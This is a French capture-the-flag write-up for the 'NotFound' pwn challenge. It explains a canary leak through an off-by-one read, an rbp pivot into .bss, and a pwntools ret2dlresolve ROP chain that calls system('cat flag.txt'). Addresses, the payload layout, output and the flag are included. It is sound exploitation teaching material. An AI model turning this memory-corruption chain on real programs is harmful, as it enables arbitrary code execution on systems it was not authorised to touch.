# NotFound — Pwn

- **ID :** 58
- **Catégorie :** pwn
- **Type :** dynamic
- **Service :** `nc pwn-notfound.challenges.bsides.shellmates.club 11407`
- **Fichiers fournis :** `dist.zip` (`main.c`, binaire `chall`)
- **Flag :** `shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}`

## 1. Contexte et énoncé

> I just started learning pwn. They said this one is easy, but we lost libc.
> I don't know what to do. Can you help me?

Le thème est clair : **aucune libc n'est fournie** et le service n'en divulgue
pas. On ne pourra donc pas faire un ret2libc classique avec `system` et
`"/bin/sh"` à des adresses connues. La solution visée est **ret2dlresolve** :
faire résoudre dynamiquement `system` par l'éditeur de liens lui-même.

## 2. Analyse du binaire

```c
void gadgets() {
    __asm__("pop %rdi; ret");
}

void vuln() {
    char buf[40];
    printf("Name: ");
    read(0, buf, 41);
    printf("Hello, %s\n", buf);
    puts("We lost our library. Can you find it?");
    printf("> ");
    read(0, buf, 0x200);
    puts("Not found.");
}
```

Le binaire est non-PIE, avec canary, NX et Partial RELRO :

```text
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
```

Fonctions et gadgets utiles :

```text
$ nm -n chall | grep -E 'gadgets|vuln|main'
00000000004011b6 T gadgets
0000000000401285 T vuln
0000000000401344 T main

$ objdump -d -M intel chall
  4011d1: 5f             pop rdi
  4011d2: c3             ret
```

Le binaire n'importe que `read`, `printf`, `puts`, `setvbuf`,
`__stack_chk_fail`, `__libc_start_main`. Il n'y a **pas de gadget
`pop rsi`/`pop rdx`/`syscall`** : le seul gadget fourni est `pop rdi ; ret`.

### Layout de `vuln`

```text
rbp-0x30  buf[40]          (0x28 = 40 octets)
rbp-0x08  canary           (buf + 0x28)
rbp       saved rbp        (buf + 0x30)
rbp+0x08  adresse de retour (buf + 0x38)
```

Deux lectures dans le même buffer :

1. `read(0, buf, 41)` : 41 octets pour un buffer de 40. **Off-by-one** qui
   écrase l'octet de poids faible du canary (le 41e octet). Or le canary
   x86-64 a toujours son octet de poids faible à `0x00`.
2. `read(0, buf, 0x200)` : gros débordement, mais il faut passer le contrôle
   du canary à la fin de `vuln`.

![Ghidra — décompilation de vuln() pour NotFound](img/bsides/ghidra-notfound.png)

*Capture Ghidra : la routine vulnérable et ses appels `read`/`write` dans le binaire sans libc.*

## 3. Étape 1 — fuite du canary avec l'off-by-one

On envoie 41 octets : `b"A"*40 + b"B"`. Le `'B'` (`0x42`) remplace le `0x00`
de poids faible du canary. Ensuite :

```c
printf("Hello, %s\n", buf);
```

`buf` n'est pas terminé par un nul (on a écrit dans les 40 octets) et le
canary a perdu son `0x00` initial. `%s` continue donc à lire la mémoire de la
pile : les 7 octets restants du canary, puis `saved rbp`, puis l'adresse de
retour (qui contient un `0x00` et arrête l'affichage).

Exemple de sortie observée en local :

```text
Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAB<7 octets canary><6 octets rbp>
```

En pratique, on reçoit après `Hello, ` :

```python
leak = p.recvuntil(b"\n")[:-1]
# leak[0:40]  = 'A'*40
# leak[40]    = 'B'
# leak[41:48] = canary[1:8]
canary = b"\x00" + leak[41:48]
```

Le script vérifie que `len(leak) >= 48`. Si un octet du canary vaut `0x00` ou
`0x0a` (nouvelle ligne), le `%s` s'arrête trop tôt ou `recvuntil(b"\n")` coupe
trop tôt ; il suffit de se reconnecter (probabilité faible, quelques pourcents).
On ne sauvegarde pour l'instant que les 8 octets du canary ; on n'a même pas
besoin de l'adresse de pile pour la suite.

## 4. Étape 2 — débordement et pivot vers la BSS

Avec le canary connu, on peut écraser `buf`, remettre le bon canary, écraser
`saved rbp` et l'adresse de retour pendant le second `read`.

Le problème : pour faire du ret2dlresolve classique avec pwntools, il faut
écrire les fausses structures ELF (`Elf64_Sym`, `Elf64_Rela`, chaîne `"system"`)
dans une zone mémoire inscriptible à **adresse fixe** proche du binaire —
typiquement la `.bss` (ici `0x404800` est libre). Or on n'a pas de gadget pour
contrôler `rsi`/`rdx`, donc on ne peut pas appeler directement
`read(0, bss, n)`.

L'astuce : `saved rbp` est dépilé par `leave` juste avant `ret`. On le contrôle.
On peut donc sauter **au milieu de `vuln`**, à l'adresse `0x401308` :

```asm
401308: lea    rax,[rbp-0x30]
40130c: mov    edx,0x200
401311: mov    rsi,rax
401314: mov    edi,0x0
401319: call   read@plt
```

Avec `rbp = BSS + 0x30`, ce code appelle :

```c
read(0, BSS + 0x30 - 0x30, 0x200);
// soit read(0, 0x404800, 0x200)
```

C'est exactement ce qu'il nous faut : la suite du code continue sur
`puts("Not found.")`, puis vérifie le canary à `[rbp-8] = BSS+0x28` (on y
placera le vrai canary), puis exécute `leave; ret` :

- `leave` fait `rsp = rbp = BSS+0x30`, puis `pop rbp` lit le qword à `BSS+0x30` ;
- `ret` saute à l'adresse stockée à `BSS+0x38`.

Notre second étage (lu dans `0x404800`) est donc agencé ainsi :

```text
BSS+0x00 : 40 octets de remplissage
BSS+0x28 : canary (8 octets)           <- vérifié par la fin de vuln
BSS+0x30 : faux saved rbp (8 octets)
BSS+0x38 : début de la chaîne ROP
BSS+0x100: fausses structures ret2dlresolve (data_addr = 0x404900)
```

Le premier étage envoyé au second `read` de `vuln` est, lui :

```python
stage1 = b"A" * 40 + canary + p64(BSS + 0x30) + p64(0x401308)
```

Après le débordement, `vuln` vérifie le canary restauré (ok), `leave` charge
`rbp = 0x404830`, `ret` saute à `0x401308`, qui lit notre `stage2` dans la BSS.

## 5. Étape 3 — ret2dlresolve sans libc

Dans la BSS, on construit le payload avec `pwnlib` :

```python
dl = Ret2dlresolvePayload(elf,
                          symbol="system",
                          args=["cat flag.txt"],
                          data_addr=0x404900)
```

`Ret2dlresolvePayload` fabrique :

- la chaîne `"system\0"` ;
- un faux `Elf64_Sym` dont `st_name` pointe vers cette chaîne ;
- une fausse `Elf64_Rela` dont `r_info` pointe vers ce symbole ;
- l'argument `"cat flag.txt\0"` et renvoie son adresse dans `dl.real_args[0]`
  (ici `0x404938`).

L'index de relocation calculé est `dl.reloc_index` (ici `0x2cc`). La chaîne
ROP dans la BSS est :

```python
chain = [
    POP_RDI,        # 0x4011d1 : pop rdi ; ret
    dl.real_args[0],# adresse de "cat flag.txt"
    PLT0,           # 0x401020 : entrée du résolveur PLT
    dl.reloc_index, # index de la fausse relocation
    0,              # adresse de retour après system (plantage propre)
]
```

On n'ajoute **pas** de gadget `ret` d'alignement ici : testé en local, la
version sans `ret` aligne correctement l'appel à `system`, alors qu'un `ret`
supplémentaire provoquait un plantage dans la libc (`movaps` sur pile mal
alignée). Le mieux est toujours de tester.

Au moment où `ret` saute à `PLT0`, la pile contient `reloc_index` en sommet.
`PLT0` pousse `link_map`, saute au résolveur dynamique de `ld.so`, qui lit
notre fausse `Elf64_Rela` et notre faux `Elf64_Sym` dans la BSS, résout
`system`, puis appelle `system(dl.real_args[0])`. Le programme exécute donc
`cat flag.txt` et affiche le flag. Aucune adresse de libc n'a été nécessaire.

## 6. Test et résultat

Test local avec un `flag.txt` factice :

```text
$ python3 solve.py local
FLAG{local_test_notfound}
```

Test contre le service distant :

```text
$ python3 solve.py
[*] Sortie: b'We lost our library. Can you find it?\n> Not found.\nNot found.\nshellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}\n'
FLAG: shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}
```

On voit les deux `Not found.` : un premier après le débordement initial, un
second après le retour dans `0x401308` et la lecture du second étage.

## 7. Pièges de débutant

- **Chercher la libc coûte que coûte.** L'énoncé dit qu'elle est perdue :
  ret2dlresolve est la piste prévue, et le gadget `pop rdi; ret` fourni
  expressément sert à passer l'argument à `system`.
- **Oublier de restaurer le canary.** Le second `read` déborde aussi le
  canary : si on ne remet pas les 8 octets exacts, `__stack_chk_fail` tue le
  processus avant le ROP.
- **Ne pas prévoir le cas où le leak est tronqué.** Le canary aléatoire peut
  contenir `0x00`, et `saved rbp` peut contenir `0x0a` (`\n`) ; il faut
  retenter la connexion au lieu de planter.
- **Vouloir écrire en BSS avec `read` sans contrôle de `rsi`.** Le pivot par
  `rbp` vers `0x401308` est le cœur du challenge : `rbp` est notre seul
  registre de base contrôlable.
- **Mettre un `ret` d'alignement sans tester.** Une chaîne ROP correcte peut
  quand même planter dans `system` à cause de l'alignement.

## 8. Fichiers produits

- `challenges/pwn/notfound/solve.py` — exploit complet et testé contre le service distant
- `challenges/pwn/notfound/chall` — binaire extrait de `dist.zip`
